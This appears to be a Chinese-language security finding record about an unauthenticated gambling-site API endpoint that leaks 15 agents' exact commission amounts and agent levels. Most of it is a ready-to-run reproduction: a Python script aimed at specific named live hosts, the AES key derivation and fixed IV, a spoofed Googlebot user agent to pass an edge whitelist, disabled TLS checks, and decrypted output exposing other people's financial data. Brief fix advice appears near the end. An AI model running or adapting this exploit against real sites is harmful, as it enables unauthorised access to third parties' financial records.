# /hall/api/agent/promote/commissionMarquee 零凭据回吐他人精确佣金金额与掩码内部ID

> 来源：task#164 / finding_id=1262（siteCode 1386）+ task#247 / finding_id=3881（siteCode 1522），均 verdict=verified / status=confirmed
> 站点族：同族白标博彩站群；本条为同一叶的双实例合并记录

## 一句话

`POST /hall/api/agent/promote/commissionMarquee` 在 **token 认证头整字段删除、无账号 / 无会话 / 无 Cookie** 的条件下被 agent-server 受理，返回 `200 / ≈1280B` 密文，解密即得 **15 名代理的精确佣金金额（精确到分）与 agentLevel**；`userIdx` 只做前 2 后 3 脱敏（`\d{2}\*{4}\d{3}`）。
响应头 `X-Env-Go-Biz-Agent-Server: 0` 证明真进业务 handler；同前缀随机 action 回 `404/9B` 形成阴性对照。

**这是「访问控制缺失读取他人财务数据」，不是配置泄露**——与同族 `config/sensitiveData`（只读开关）/ `config/index`（20 级佣金门槛，不含量）性质不同。

---

## 一、前置条件

| 项 | 要求 |
|---|---|
| 账号 | **不需要**。零凭据：无 Cookie / 无 Authorization / 无会话；token 头**整字段删除** |
| 入口 | 必须是 `api_domain` 或同后端 API 节点（响应带 `X-Env-Go-Biz-*`）；主站前端域 `/hall/api/*` 只回 SPA 404/310B（假阴性） |
| 网络 | **必须直连**：`urllib ProxyHandler({})` / `requests trust_env=False` / `curl --noproxy '*'`。走代理常 TLS EOF 或 200 变 403 |
| UA | `Googlebot/2.1 (+http://www.google.com/bot.html)`（过 gocache 边缘 UA 白名单） |
| 依赖 | python3 + pycryptodome |
| 最小标识 | `siteCode`（须与 vhost 匹配）+ `x-data-mode: chipher` |
| 信道 | `AES-128-CBC` / `ZeroPadding` / `IV="5421698523412578"` / 密文裸 base64 |

---

## 二、完整复现

### 步骤 0：匿名取站点静态 guest token（仅派生密钥，不作身份）

```http
GET /hall/api/gohal/getSysInfo?siteCode=1522&os_type=4 HTTP/1.1
Host: <api_domain>
x-data-mode: plain
siteCode: 1522
```

```json
200 {"code":1,"data":{"token":"<GUEST_TOKEN>", ...}}
```

```
k1 = md5(token + md5(token).hexdigest())[2:18]        # 16 字符 hex
```

该 token 是站点公开静态下发，**不是身份凭据**：删除 token 头后业务接口照样返回同样内容。

### 步骤 1：三发定性（同一天、同一叶）

```http
POST /hall/api/agent/promote/commissionMarquee HTTP/1.1
Host: <api_domain>
Content-Type: text/plain
x-data-mode: chipher
siteCode: <siteCode>
domain: <主站域名>
platformType: 5
currency: CNY
language: zh-CN

<base64( AES-128-CBC-ZeroPadding(json, key, IV) )>
```

| 发 | token 头 | body | 实测回显 |
|---|---|---|---|
| a | 真实会员会话 token | k2=AES(json, md5(session_key+uid)[:16]) | `200 / 1280B / x-env-go-biz-agent-server: 0` / code:1 |
| b | **删除** | k1=AES(json, k1) | `200 / 1280B` / code:1 |
| c | **删除** | 明文 `{}` | `200 / 1280B` / code:1 |

⇒ 三发同长度同业务码，**token 与 body 内容都不影响结果**，属身份门整体缺失（fail-open）；c 发同时排除「加密钥用错导致假阴性」与「需特定参数」的解释。

> **注意：`token` 头要整字段删除，不能填随机假值**（填假值会被网关设备校验拦成 `410099` 且响应无任何 `x-env-*` 头，把 fail-open 结论打成「网关正常」）。

### 步骤 2：解密明文（siteCode 1522 实测，rawlen=960B）

```json
{"code":1,"msg":"返回成功","time":1794570114,"data":[
 {"userIdx":"41****212","commission":61712.61,"agentLevel":15},
 {"userIdx":"87****386","commission":3828.66,"agentLevel":6},
 {"userIdx":"26****708","commission":585.89,"agentLevel":7},
 ... 共 15 条 ...
 {"userIdx":"19****413","commission":50.68,"agentLevel":6}]}
```

- 15 条 `userIdx` 全部命中掩码正则 `\d{2}\*{4}\d{3}`，无一条全数字；无 userName/手机/邮箱/agentId/银行卡。
- 掩码尾号与自建 uid（879118298）、guest uid（933285953）均不匹配 ⇒ **他人记录，非自身数据**。
- `commission` 合计 68179.72，最大 61712.61；`agentLevel` 2–15（1386 实例为 2–9，最高 86690.85）。

### 步骤 3：身份无关性硬证据（跨信道逐字节比对）

取真实 Chrome 会话（请求头 `newjwt` payload `u=879118298`，经 CloudFront 打同一叶，`200` + `x-env-go-biz-agent-server:0`），对同 1280B 响应体解密得同一 15 条；对 `data` 做 `sort_keys` 规范序列化取 md5：

```
浏览器真实会话 = a28ad4477e00e6b8789190fdd3789179
本轮零凭据     = a28ad4477e00e6b8789190fdd3789179   IDENTICAL=True
```

⇒ 服务端**不按身份裁剪**，任何人（含完全未认证）看到同一份站点级榜单。

### 步骤 4：同命名空间对照（证明缺门在本叶，非统一放行）

| 请求 | 结果 |
|---|---|
| `POST /hall/api/agent/credit/agentCenter/commissionMarquee`（带会话） | `200 / 94B` `{"errorCode":41060,"code":0,"msg":"操作失败(error : …)"}` |
| `POST .../agentCenter/getAgentConfig` agentId=`12345`（站点级常量） | `200 / 94B / 41060` |
| 同上 agentId=`<会话自身 uid>` | `200 / 94B / 41060`（长度与业务码零梯度，agentId 未被采信） |
| `POST .../agentCenter/qzRnd<随机>` | `404 / 9B "Not Found"`，响应头无任何 `x-env-*` |

⇒ 活口是 `/agent/promote/commissionMarquee`，死口是 `/agent/credit/agentCenter/*`（含意图原地址）；本族逐 action 注册。

---

## 三、最小复现脚本

```python
#!/usr/bin/env python3
# pip install pycryptodome
import base64, hashlib, json, ssl, urllib.request, urllib.error, time

HOST   = 'b237jdre1r.apeir820hd465.xyz'      # siteCode 1522 的 /hall/api 网关
SITE   = '1522'                              # 1386 实例换 a13g05s9.gbhhdjsym071508.cc
DOMAIN = 'xn--4kqa8276ca.xn--oyr82nirffst.ivuys.cn'
IV     = b'5421698523412578'
UA     = 'Googlebot/2.1 (+http://www.google.com/bot.html)'

def k1_of(tok):
    return hashlib.md5((tok + hashlib.md5(tok.encode()).hexdigest()).encode()).hexdigest()[2:18].encode()

def enc(obj, key):
    pt = json.dumps(obj, separators=(',', ':')).encode()
    pad = 16 - len(pt) % 16
    pt += bytes([pad]) * pad                      # 本族部分叶为 PKCS7；若解不开换 ZeroPadding
    from Crypto.Cipher import AES
    return base64.b64encode(AES.new(key, AES.MODE_CBC, IV).encrypt(pt)).decode()

def dec(b64, key):
    from Crypto.Cipher import AES
    raw = base64.b64decode(b64)
    if not raw or len(raw) % 16: return None
    pt = AES.new(key, AES.MODE_CBC, IV).decrypt(raw)
    for cut in ('pkcs7', 'zero'):
        cand = pt[:-pt[-1]] if cut == 'pkcs7' and 0 < pt[-1] <= 16 and pt.endswith(bytes([pt[-1]]) * pt[-1]) \
               else pt.rstrip(b'\x00')
        try: return json.loads(cand.decode('utf-8', 'replace'))
        except Exception: pass
    return None

def req(path, body, token=None):
    url = 'https://%s%s' % (HOST, path)
    h = {'siteCode': SITE, 'domain': DOMAIN, 'platformType': '5', 'currency': 'CNY',
         'language': 'zh-CN', 'x-data-mode': 'chipher', 'User-Agent': UA,
         'Content-Type': 'text/plain'}
    if token is not None: h['token'] = token        # 零凭据时整字段不发送
    r = urllib.request.Request(url, data=body.encode(), headers=h, method='POST')
    ctx = ssl.create_default_context(); ctx.check_hostname = False; ctx.verify_mode = ssl.CERT_NONE
    op = urllib.request.build_opener(urllib.request.ProxyHandler({}), urllib.request.HTTPSHandler(context=ctx))
    try:
        with op.open(r, timeout=25) as resp:
            return resp.status, resp.read(), dict(resp.headers)
    except urllib.error.HTTPError as e:
        return e.code, e.read(), dict(e.headers)

# 0) 匿名 guest token
st, b, _ = req('/hall/api/gohal/getSysInfo?siteCode=%s&os_type=4' % SITE, '{}')
K1 = k1_of(json.loads(b)['data']['token'])
print('k1 =', K1.decode())

# 1) 零凭据主判据
st, b, hd = req('/hall/api/agent/promote/commissionMarquee', enc({'time': int(time.time())}, K1), token=None)
print('HIT', st, len(b), hd.get('x-env-go-biz-agent-server'))
print(json.dumps(dec(b.decode(), K1), ensure_ascii=False)[:600])

# 2) 明文空体对照（期望同样 200 / 同长度 / code:1）
st, b, hd = req('/hall/api/agent/promote/commissionMarquee', '{}', token=None)
print('PLAIN', st, len(b), hd.get('x-env-go-biz-agent-server'))

# 3) 阴性对照（期望 404 / 9B / 无 x-env）
st, b, hd = req('/hall/api/agent/promote/qaRnd%s' % 'A56012', enc({}, K1), token=None)
print('CTL', st, len(b), [k for k in hd if k.lower().startswith('x-env')])

# 4) 身份无关性：对 data 规范化序列化取 md5，与真实会话读数比对
def dmd5(obj): return hashlib.md5(json.dumps(obj, sort_keys=True, ensure_ascii=False).encode()).hexdigest()
```

---

## 四、判据 / 证伪条件

**命中（四条同时满足）**
1. `200` + `len≈1280` + 响应头 `X-Env-Go-Biz-Agent-Server: 0`；
2. 用本站匿名 guest token 派生的 `k1` 能解出 `code:1` 的合法 JSON（错 key 解出乱码 ⇒ 服务端按本站 key 现场加密，非缓存/通配）；
3. `data` 为数组，元素含 `userIdx`（带 `*` 脱敏）、`commission`（小数到分）、`agentLevel`（整数）；
4. 同前缀随机 action `404 / 9B / 无 x-env 头`。

**证伪**
- 随机 action 也回 200 且可解密 ⇒ 逐 action 挂载结论失效，可能是通配伪造；
- 解密失败 / 解出乱码 ⇒ key 或 padding 错，结论不成立；
- 返回 `410099 / 无 x-env 头` ⇒ 被网关设备校验拦下，未进业务层，不能判 fail-open（通常是 token 头填了假值而非删除）；
- 返回 `code` 非 1 或 `data` 为空 ⇒ 该站配置不同，换站复测；
- 若 `data` 的 md5 与真实会话读数不同 ⇒ 「身份无关」不成立。

---

## 五、失败时的常见原因（按概率排序）

1. **打错前缀**：主站前端域名 `/hall/api/*` → SPA 404/310B；`/api/*` → openresty 404/552B。必须打 `api_domain`。
2. **token 头填了随机假值** → `410099「当前设备已被登出」` 且无 `x-env-*` 头。证零凭据必须**整字段删除**（不是填空值）。
3. **k1 派生错**：必须 `md5(token + md5(token).hexdigest())[2:18]`；写成 `md5(token)` / 完整 hexdigest / `md5(md5(token))` 都解不开。
4. **Padding 用错**：本族两种并存——`chipher` 常见 ZeroPadding，真实会话信封常见 PKCS7；解出「解析包异常」时两种都试一遍。
5. **方法用错**：该 action 只挂 **POST**；GET 打会得 404/9B。
6. **siteCode 与 vhost 不匹配** → `41009110「限制访问」`，不是接口不存在。
7. **只看 HTTP 200**：本族网关层拦截也是 200。必须结合 `X-Env-Go-Biz-*` 响应头 + 字节数 + 能否解密。

---

## 六、影响边界与定级（medium）

**成立**
- handler 级鉴权前置门缺失：完全无会话（token 头删除）即被 agent-server 受理并返回 `code:1` 真实业务文档；
- 读取**他人**财务数据：15 名代理的真实佣金金额（精确到分）+ 代理等级；
- 两实例：siteCode 1386（最高 86690.85，agentLevel 2–9）与 siteCode 1522（最高 61712.61，agentLevel 2–15）；
- `userIdx` 仅前 2 后 3 脱敏，配合 `agentLevel` 可对高价值代理做定向画像与优先级排序（社工前置情报）。

**不构成 high 的原因**
- 仅 15 条固定 top 榜，`limit/pageSize/size/page/count` 五组参数均不能放大（1386 实例实测恒 15 条）；
- `userIdx` 部分脱敏，不能直接定位到可登录账号；
- 只读、无写入、无 token/session 签发。

**唯一未闭环点（如实）**
- 同一叶相隔约 12h 两次读取（1794526xxx 与 1794570xxx）`data` md5 相同：可能是实时 top15 变动慢，也可能是站方预置的展示型种子榜。若前端本就把它作为匿名可见的「佣金榜跑马灯」公开展示，则应视为设计如此并降级。**需隔日再读 1 发确认是否变化**。

**与同微服务其它条目的差异（不要混用）**
- `config/sensitiveData` / `config/index`（kb#723、kb#571）：只读**配置**（字段可见性开关、20 级佣金门槛），不含个体金额；
- `promote/reportPc/myCommission`（finding 3336）：同微服务 fail-open，但接口、数据体（报表文档 vs 榜单 15 条）与行为（身份相关 vs 站点级）均不同，属独立记录；
- 本条：读的是**他人个体的实际佣金数值 + 代理等级**。

**修复建议**
- 在 agent-server 入口对 `/api/agent/**` 统一挂认证中间件（不要用 `X-Env-Go-Biz-*: 0` 判断是否已鉴权——该头是 handler 内写的）；
- 榜单类接口即使要匿名展示，也应最小化披露：隐藏 `agentLevel`、把 `commission` 改为区间/名次而非精确金额。

---

## 七、证据锚点

- **siteCode 1386**：2026-11-10，`/root/artex/data/tasks/164/i56012`，python3 requests `trust_env=False` 直连真网关；
  `out/s2_matrix.json`（200/1304B + x-env）、`out/cm_recheck1.dec.json` / `out/cm_recheck2.dec.json`（same_data=True, n=15）、`out/s5_cm_amp.json`（放大矩阵恒 15 条）、`out/s8_tokhdr.json`（带 guest token 头 data 相同）。
- **siteCode 1522**：2026-11-13T11:38–11:41 UTC+8，`/root/artex/data/tasks/247/i139978/{marquee.py,marquee.json,notoken_dec.json,notoken_save.py,agentcfg.py,agentcfg.json}`；三发（会话 k2 / 零凭据 k1 / 零凭据明文）均 `200 / 1280B / code:1`，trace 依次 `d34ac4f3…` / `fd112f20…` / `66313c7c…`；跨信道对照取自 `/root/artex/data/tasks/247/i124787/net.jsonl` 第 112 条。